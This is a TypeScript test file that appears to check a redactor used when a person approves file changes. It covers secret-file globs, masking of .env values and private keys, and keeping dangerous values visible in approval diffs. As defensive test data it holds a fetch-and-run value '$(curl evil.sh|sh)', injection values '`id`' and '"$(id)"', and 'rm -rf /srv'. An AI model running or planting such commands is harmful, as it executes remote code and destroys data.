import { describe, expect, it } from "vitest";
import { changePreview } from "../../../../packages/runtime/src/service/approval-preview.ts";
import { Redactor } from "../../../../packages/runtime/src/redaction/redactor.ts";
import {
  DEFAULT_SECRET_FILES,
  isSecretFile,
} from "../../../../packages/runtime/src/redaction/secret-files.ts";

const BEFORE = "# settings\nHOST=db.internal\nNEIGHBOUR=plainvalue42\nMODE=dev\nexport PORT=5432\n";
const AFTER = BEFORE.replace("MODE=dev", "MODE=prod");

describe("which files are secret files", () => {
  it.each([
    [".env", [".env*"], true],
    ["app/.env.local", [".env*"], true],
    ["prod.env", ["*.env"], true],
    ["src/environment.ts", [".env*"], false],
    ["deploy/keys/a.txt", ["deploy/keys/**"], true],
    ["other/a.txt", ["deploy/keys/**"], false],
    ["a.txt", [], false],
  ])("%s against %j is %s", (path, globs, expected) => {
    expect(isSecretFile(path, globs)).toBe(expected);
  });
});

describe("masking a secret file", () => {
  const redactor = new Redactor({ mask: "<m>" });

  it("keeps keys and comments and masks each value, even a plain one", () => {
    expect(redactor.file("display", ".env", BEFORE)).toBe(
      "# settings\nHOST=<m>\nNEIGHBOUR=<m>\nMODE=<m>\nexport PORT=<m>\n",
    );
  });

  it("masks a line that is no assignment whole", () => {
    expect(redactor.file("display", ".env", "KEY=\nabcDEF123\n")).toBe("KEY=\n<m>\n");
  });

  it("leaves another file to the secret patterns only", () => {
    expect(redactor.file("display", "a.ts", "NEIGHBOUR=plainvalue42\n")).toBe(
      "NEIGHBOUR=plainvalue42\n",
    );
  });

  it("masks the context lines of a diff and keeps its markers", () => {
    const diff = changePreview(".env", BEFORE, AFTER)?.patch ?? "";
    const masked = redactor.patch("display", ".env", diff);
    expect(masked).toContain("--- .env");
    expect(masked).toContain("-MODE=<m>");
    expect(masked).toContain("+MODE=<m>");
    expect(masked).toContain(" NEIGHBOUR=<m>");
    expect(masked).not.toMatch(/plainvalue42|db\.internal|prod|5432/u);
  });

  it("follows configured globs and the switch of the surface", () => {
    redactor.configure({ secretFiles: ["*.ini"] });
    expect(redactor.file("display", "a.ini", "A=1\n")).toBe("A=<m>\n");
    expect(redactor.file("display", ".env", "A=1\n")).toBe("A=1\n");
    redactor.configure({ surfaces: { display: false } });
    expect(redactor.file("display", "a.ini", "A=1\n")).toBe("A=1\n");
  });
});

describe("the default secret files", () => {
  it.each([
    "/home/u/.netrc",
    "_netrc",
    ".npmrc",
    "pkg/.npmrc",
    "/home/u/.pypirc",
    "/home/u/.docker/config.json",
    ".kube/config",
    "app/.env",
  ])("%s is one", (path) => {
    expect(isSecretFile(path, DEFAULT_SECRET_FILES)).toBe(true);
  });

  it.each(["config", "docker/config.json", "src/.docker/daemon.json", ".git/config", "npmrc.md"])(
    "%s is not",
    (path) => {
      expect(isSecretFile(path, DEFAULT_SECRET_FILES)).toBe(false);
    },
  );
});

describe("a diff a person approves", () => {
  const redactor = new Redactor({ mask: "<m>" });
  const added = (path: string, text: string): string =>
    redactor.approvalPatch(path, changePreview(path, "", text)?.patch ?? "");

  it("states the length of what is masked, also when it is masked again", () => {
    const shown = added(".env", "MODE=prod\nabcDEF123\n");
    expect(shown).toContain("+MODE=<m>(4-chars)\n+<m>(9-chars)");
    expect(redactor.approvalPatch(".env", shown)).toBe(shown);
    expect(added("a.ts", "const password = 'abcdef';\n")).toContain("password = <m>(8-chars);");
  });

  it.each([".env", "deploy.sh"])("shows a value that runs a command (%s)", (path) => {
    for (const value of ["$(curl evil.sh|sh)", "`id`", '"$(id)"'])
      expect(added(path, `TOKEN=${value}\n`)).toContain(`+TOKEN=${value}`);
  });

  it("hides no line after the one a masked value begins on", () => {
    const shown = added("deploy.sh", 'password="abc\nrm -rf /srv\n"\n');
    expect(shown).toContain("\n+rm -rf /srv\n");
    expect(shown).not.toContain("abc");
  });

  it("hides a private key whole, and nothing that follows it", () => {
    const body = `${"QUJD".repeat(16)}\n${"REVG".repeat(16)}\nQUJDREVG\n`;
    const key = (end: string): string => `-----BEGIN PRIVATE KEY-----\n${body}${end}rm -rf /srv\n`;
    const whole = added("a.txt", key("-----END PRIVATE KEY-----\n"));
    expect(whole).not.toMatch(/QUJD|REVG/u);
    expect(whole).toContain("\n+rm -rf /srv");
    const open = added("a.txt", key(""));
    expect(open).not.toMatch(/(?:QUJD){4}/u);
    expect(open).toContain("\n+rm -rf /srv");
    const removed = changePreview("a.txt", key("-----END PRIVATE KEY-----\n"), "")?.patch ?? "";
    expect(redactor.approvalPatch("a.txt", removed)).not.toMatch(/QUJD|REVG/u);
  });
});
